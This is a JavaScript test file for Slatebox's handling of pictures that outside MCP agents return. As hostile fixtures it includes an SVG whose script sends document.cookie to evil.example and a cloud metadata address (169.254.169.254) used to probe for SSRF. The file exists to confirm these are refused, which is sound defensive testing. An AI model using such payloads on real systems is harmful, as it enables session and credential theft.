// Pictures from outside agents (enterprise/server/result-pictures.mjs, claims audit 2026-12-11): an
// MCP answer's image block lands on the slate as one photo note, through the diagram import's picture
// path (server/diagram-import/pictures.mjs) and the app's photo service.
//   - only what the answer itself carries (base64): nothing is fetched from an address it names;
//   - told by its first bytes: PNG, JPEG, GIF or WebP; an SVG (script and all) or another kind is
//     left out and named; a picture larger than 8 MB is left out and named, never decoded;
//   - cleaned as a phone's photo is and stored under the asker's upload names; removed again when
//     its note is not placed; a picture never reaches a model's prompt.
// Run: node --import ./scripts/one-engine.mjs --import ./scripts/enterprise-resolve.mjs --test scripts/connectors-pictures.test.mjs
import assert from 'node:assert/strict'
import { after, before, test } from 'node:test'
import { createRequire } from 'node:module'
import { startMcpTestServers } from './mcp-test-servers.mjs'
import { createMcpFetch } from '../enterprise/server/mcp-fetch.mjs'
import { callTool, discover } from '../enterprise/server/mcp-session.mjs'
import { quarantine, resultsEnvelope, resultsSummary } from '../enterprise/server/results.mjs'
import { AGENT_LEFT_OUT, settleAgentPictures } from '../enterprise/server/result-pictures.mjs'
import { createConnectorService, memoryStore } from '../enterprise/server/service.mjs'
import { sanitizeClientName } from '../web/app/imports/api/common/agent-label.mjs'
import { cleanPhoto, PhotoRefused } from '../web/app/server/common/photo-clean.mjs'
import { PICTURE_KINDS } from '../web/app/server/diagram-import/pictures.mjs'
import { connectorSuggestions } from './connector-suggestions-world.mjs'
import * as app from './fixtures/picture-in-use.mjs'

const appRequire = createRequire(new URL('../web/app/package.json', import.meta.url))
const sharp = appRequire('sharp')

let servers
let fetch
const fetched = []
before(async () => {
  servers = await startMcpTestServers()
  fetch = createMcpFetch({ devOrigins: [servers.origin], onRequest: (url) => fetched.push(url) })
})
after(() => servers.close())

// ---- pictures made here ----------------------------------------------------------------------------

const png = (width, height) => sharp({ create: { width, height, channels: 3, background: { r: 200, g: 60, b: 60 } } }).png().toBuffer()
const SCRIPTED_SVG = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><script>fetch("https://evil.example/"+document.cookie)</script><rect width="10" height="10"/></svg>')
// A Windows bitmap: a real picture, but not one Slatebox brings in.
const BMP = Buffer.concat([Buffer.from('BM', 'latin1'), Buffer.alloc(60, 1)])
const image = (bytes, mimeType = 'image/png', extra = {}) => ({ type: 'image', data: Buffer.from(bytes).toString('base64'), mimeType, ...extra })

// ---- the app's photo service, over memory ----------------------------------------------------------

function photoService() {
  let n = 0
  const stored = new Map()
  const removed = []
  return {
    stored,
    removed,
    service: {
      cleanPicture: (bytes) => cleanPhoto(bytes, { kinds: PICTURE_KINDS }),
      async store({ userId, bytes, type, ext }) {
        const key = `2026/12/11/u_${userId}_R${String(++n).padStart(16, '0')}.${ext}`
        stored.set(key, { bytes, type })
        return { key, url: `https://files.slatebox.test/${key}` }
      },
      async remove(key) {
        removed.push(key)
        stored.delete(key)
      },
    },
  }
}

// ---- an invited agent whose search answers what the test sets --------------------------------------

function makeWorld({ photos = photoService(), applyOperations = null, gallery = null, planTools = ['search'] } = {}) {
  const slate = { _id: 'slate1', shareId: 'share1', userId: 'ada', revision: 1, nodes: [{ options: { id: 'n0', text: 'Checkout', xPos: 0, yPos: 0, width: 200, height: 80 }, relationships: { associations: [] } }] }
  const live = connectorSuggestions(slate)
  const prompts = []
  const world = { slate, live, prompts, photos, answer: null, searches: 0 }
  const service = createConnectorService({
    connections: memoryStore(),
    suggestions: live.suggestions,
    fetch,
    // The real MCP session (its tool check included), its search answer replaced by the test's.
    session: {
      discover,
      callTool: async (...args) => {
        const raw = await callTool(...args)
        if (!planTools.includes(args[2]?.name) || !world.answer) return raw
        world.searches++
        return typeof world.answer === 'function' ? world.answer(world.searches) : world.answer
      },
    },
    model: async ({ tool, system, user }) => {
      prompts.push({ tool: tool.name, system, user })
      // Each planning round calls the next of planTools (search: { query }, create_view: { elements }), then is done.
      const round = prompts.filter((p) => p.tool === 'plan_calls').length
      if (tool.name === 'plan_calls') return round > planTools.length ? { calls: [], done: true } : { calls: [{ tool: planTools[round - 1], arguments: planTools[round - 1] === 'search' ? { query: 'logo' } : { elements: '[]' } }] }
      return { groups: [{ label: 'Found', notes: [{ key: 'a', text: 'The new logo' }] }] }
    },
    applyOperations: applyOperations || live.applyOperations,
    access: {
      forUser: async (shareId, userId) => (shareId === 'share1' && userId === 'ada' ? { slate, canRead: true, canEdit: true } : null),
      reload: async () => slate,
    },
    firstName: async (userId) => userId[0].toUpperCase() + userId.slice(1),
    sanitizeName: sanitizeClientName,
    presence: { plan: async () => {}, step: async () => {}, saved: async () => {}, end: async () => {} },
    devOrigins: [servers.origin],
    sleep: async () => {},
    ...(photos && { photos: photos.service }),
    ...(gallery && { gallery: async () => gallery }),
  })
  world.service = service
  world.ada = { kind: 'person', userId: 'ada', scopes: ['slates:read', 'slates:write'] }
  world.ask = async (answer, request = 'Find our logo') => {
    world.answer = answer
    const found = await service.discover(world.ada, { shareId: 'share1', address: servers.url('/open/mcp') })
    const conn = await service.connect(world.ada, { shareId: 'share1', address: found.address, name: 'Brand', tools: found.tools.map(({ name, hash, policy }) => ({ name, hash, policy })) })
    return service.call(world.ada, { connectionId: conn.connectionId, request })
  }
  world.photoOps = () => world.live.applied.flatMap(([, input]) => input.plan.operations).filter((op) => op.photo)
  return world
}

// ---- quarantine ------------------------------------------------------------------------------------

test('quarantine keeps an image block as the server sent it, never in what a model reads', async () => {
  const bytes = await png(40, 30)
  const raw = { content: [{ type: 'text', text: 'Here is the logo.' }, image(bytes, 'image/png', { alt: 'Logo\u0000 <b>mark</b>' }), { type: 'audio', data: 'AAAA', mimeType: 'audio/wav' }] }
  const clean = quarantine(raw)
  assert.equal(clean.pictures.length, 1)
  assert.equal(clean.pictures[0].dataUrl, `data:image/png;base64,${bytes.toString('base64')}`)
  assert.ok(!/[\u0000-\u001f]/.test(clean.pictures[0].alt), 'the alt text is plain text, no control characters')
  // Pictures are no longer "a later update"; a sound still is not brought in, and says so.
  assert.deepEqual(clean.left, ["1 sound or file was left out: Slatebox brings in an agent's words, links and pictures."])
  const entry = { tool: 'search', args: {}, result: clean }
  for (const words of [resultsEnvelope('Brand', [entry]), resultsSummary([entry])]) assert.ok(!words.includes(bytes.toString('base64').slice(0, 40)), 'no picture bytes in a prompt')
})

test('quarantine: an embedded image resource is a picture; another blob is a file; past 12 pictures they are counted', () => {
  const clean = quarantine({
    content: [
      { type: 'resource', resource: { uri: 'file:///logo.png', mimeType: 'image/png', blob: 'iVBORw0KGgo=' } },
      { type: 'resource', resource: { uri: 'file:///notes.pdf', mimeType: 'application/pdf', blob: 'JVBERi0=' } },
      ...Array.from({ length: 13 }, () => ({ type: 'image', data: 'R0lGODlhAQABAIAAAP///wAAACH5BAEAAAAALAAAAAABAAEAAAICRAEAOw==', mimeType: 'image/gif' })),
    ],
  })
  assert.equal(clean.pictures.filter((p) => p.dataUrl).length, 12)
  assert.deepEqual(clean.pictures.at(-1), { left: 'count', n: 2 })
  assert.match(clean.left.join(' '), /1 sound or file was left out/)
})

// ---- the answer on the slate -----------------------------------------------------------------------

test('an MCP answer with an image block lands one photo note the size a photo note is, stored as the asker', async () => {
  const world = makeWorld()
  const bytes = await png(640, 480)
  const answer = await world.ask({ content: [{ type: 'text', text: 'The new logo' }, image(bytes, 'image/png', { alt: 'Brand logo' })] })
  const ops = world.photoOps()
  assert.equal(ops.length, 1, 'one photo note')
  const [op] = ops
  assert.equal(op.kind, 'add_nodes')
  assert.deepEqual([op.width, op.height], [320, 240], 'its long side 320, its own shape')
  assert.deepEqual([op.photo.width, op.photo.height], [640, 480])
  assert.equal(op.photo.alt, 'Brand logo')
  assert.equal(op.text, undefined, 'a photo note has no words of its own')
  const [key] = world.photos.stored.keys()
  assert.match(key, /\/u_ada_/, 'stored under the asker\'s upload names')
  assert.equal(op.photo.url, `https://files.slatebox.test/${key}`)
  assert.equal(world.photos.stored.size, 1)
  // It is a suggestion like the rest of the answer: one waiting action that holds the photo note.
  const [action] = await world.live.store.list(world.slate._id)
  assert.ok(action.items.some((item) => item.kind === 'add' && item.nodeId === op.ids[0]))
  assert.deepEqual(answer.left, [])
  assert.equal(answer.added.notes, 2, 'the words and the picture')
  // The same picture twice is one note, stored once.
  const again = makeWorld()
  await again.ask({ content: [image(bytes), image(bytes)] })
  assert.equal(again.photoOps().length, 1)
  assert.equal(again.photos.stored.size, 1)
})

test('a picture larger than 8 MB, or one that is not a PNG, JPEG, GIF or WebP, is left out with a clear sentence', async () => {
  const world = makeWorld()
  const huge = Buffer.alloc(8 * 1024 * 1024 + 10, 0x41)
  huge.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a])
  const answer = await world.ask({ content: [{ type: 'text', text: 'Two pictures' }, image(huge), image(BMP, 'image/bmp'), { type: 'image', data: 'AAAA', mimeType: 'text/html' }] })
  assert.equal(world.photoOps().length, 0, 'no photo note')
  assert.equal(world.photos.stored.size, 0, 'nothing stored')
  assert.ok(answer.left.includes('1 picture was left out: larger than 8 MB.'), answer.left.join(' | '))
  assert.ok(answer.left.includes('2 pictures were left out: not a PNG, JPEG, GIF or WebP.'), answer.left.join(' | '))
  assert.ok(answer.items >= 1, 'the words still land')
})

test('an SVG with script is refused, named, whatever type the agent says it is', async () => {
  const world = makeWorld()
  const answer = await world.ask({ content: [{ type: 'text', text: 'A drawing' }, image(SCRIPTED_SVG, 'image/svg+xml'), image(SCRIPTED_SVG, 'image/png')] })
  assert.equal(world.photoOps().length, 0)
  assert.equal(world.photos.stored.size, 0)
  assert.ok(answer.left.includes(AGENT_LEFT_OUT.svg(2)), answer.left.join(' | '))
  const planned = JSON.stringify(world.live.applied.map(([, input]) => input.plan))
  assert.ok(!/script|svg/i.test(planned), 'no SVG anywhere in the plan')
})

test('no fetch: a picture named by an address stays a link, and nothing reaches that address', async () => {
  const world = makeWorld()
  const before = fetched.length
  const answer = await world.ask({
    content: [
      { type: 'text', text: 'Logo' },
      { type: 'resource_link', uri: 'https://169.254.169.254/latest/logo.png', name: 'Logo', mimeType: 'image/png' },
      { type: 'image', data: 'https://169.254.169.254/latest/logo.png', mimeType: 'image/png' },
    ],
  })
  assert.equal(world.photoOps().length, 0)
  assert.ok(fetched.slice(before).every((url) => String(url).startsWith(servers.origin)), 'only the agent server itself is reached')
  assert.ok(answer.left.some((s) => /picture was left out/.test(s)), answer.left.join(' | '))
})

test('stored pictures are removed again when the answer is not placed', async () => {
  const photos = photoService()
  const world = makeWorld({ photos, applyOperations: async () => { throw Object.assign(new Error('no'), { code: 'server_error' }) } })
  const answer = await world.ask({ content: [image(await png(100, 50))] })
  assert.equal(answer.items, 0)
  assert.equal(photos.stored.size, 0, 'nothing left in the file store')
  assert.equal(photos.removed.length, 1)
})

test('a picture in use is never cleared away: one an outside agent brought', async () => {
  const answer = { content: [image(await png(100, 50))] }
  const ask = (applyOperations) => makeWorld({ photos: { service: app.photoStore }, applyOperations }).ask(answer)
  await app.begin()
  await ask((_agent, { plan }) => app.landed('slates', { _id: 'slate1', nodes: plan.operations.filter((op) => op.photo).map((op) => ({ options: { image: op.photo.url } })) }))
  assert.equal(await app.db.slates.countDocuments({}), 1, 'it is on the slate')
  assert.deepEqual(await app.kept(), { files: 1, waits: 1 }, 'it stays, and is looked at again later')
  await app.begin()
  await ask(async () => { throw Object.assign(new Error('no'), { code: 'server_error' }) })
  assert.deepEqual(await app.kept(), { files: 0, waits: 0 }, 'nothing was saved: it goes at once')
})

test('without a file store the picture is left out and said, the words still land', async () => {
  const world = makeWorld({ photos: null })
  const answer = await world.ask({ content: [{ type: 'text', text: 'Logo' }, image(await png(100, 50))] })
  assert.equal(world.photoOps().length, 0)
  assert.ok(answer.left.includes('1 picture was left out: there is no file store here to keep it in.'), answer.left.join(' | '))
})

test('too many pictures being read at once: the picture is left out and said, the words still land, and nothing stays stored', async () => {
  const photos = photoService()
  const world = makeWorld({ photos })
  const { cleanPicture } = photos.service
  let n = 0
  photos.service.cleanPicture = async (bytes) => { if ((n += 1) === 2) throw new PhotoRefused(503, 'busy', 'Too many photos are being added right now. Try again shortly.'); return cleanPicture(bytes) }
  const answer = await world.ask({ content: [{ type: 'text', text: 'Logo' }, image(await png(100, 50)), image(await png(60, 50))] })
  assert.equal(world.photoOps().length, 0)
  assert.ok(answer.items > 0, 'the words landed')
  assert.ok(answer.left.includes('2 pictures were left out: Slatebox could not read them just now. Ask again to get them.'), answer.left.join(' | '))
  assert.equal(photos.stored.size, 0)
})

test('settleAgentPictures: past 12 pictures or 16 MB in one answer, the rest is left out', async () => {
  const photos = photoService()
  const pictures = []
  for (let k = 0; k < 14; k++) pictures.push({ dataUrl: `data:image/png;base64,${(await png(20 + k, 20)).toString('base64')}` })
  const settled = await settleAgentPictures([{ result: { isError: false, pictures } }], { photos: photos.service, userId: 'ada' })
  assert.equal(settled.notes.length, 12)
  assert.deepEqual(settled.left, [AGENT_LEFT_OUT.count(2)])
  assert.equal(photos.stored.size, 12)
})

test('pictures land from the answers the notes are made from: an earlier round\'s pictures do not', async () => {
  // An agent whose plan reads in two rounds: the first round's search answers a picture, the second
  // only words. The notes are made from the second; so are the pictures (none).
  const world = makeWorld({ gallery: [{ id: 'brand', name: 'Brand', url: servers.url('/open/mcp'), recipe: { rounds: 2 } }], planTools: ['search', 'create_view'] })
  const bytes = await png(64, 48)
  const answer = await world.ask((n) => (n === 1 ? { content: [{ type: 'text', text: 'Thumbnails' }, image(bytes)] } : { content: [{ type: 'text', text: 'The new logo' }] }))
  assert.equal(world.searches, 2, 'both rounds ran')
  assert.equal(world.photoOps().length, 0, 'no photo note from the earlier round')
  assert.equal(world.photos.stored.size, 0, 'nothing stored')
  assert.ok(answer.items >= 1, 'the words still land')
  // The same picture in the last round's answer lands.
  const last = makeWorld({ gallery: [{ id: 'brand', name: 'Brand', url: servers.url('/open/mcp'), recipe: { rounds: 2 } }], planTools: ['search', 'create_view'] })
  await last.ask((n) => (n === 1 ? { content: [{ type: 'text', text: 'Thumbnails' }] } : { content: [{ type: 'text', text: 'The new logo' }, image(bytes)] }))
  assert.equal(last.searches, 2)
  assert.equal(last.photoOps().length, 1)
})
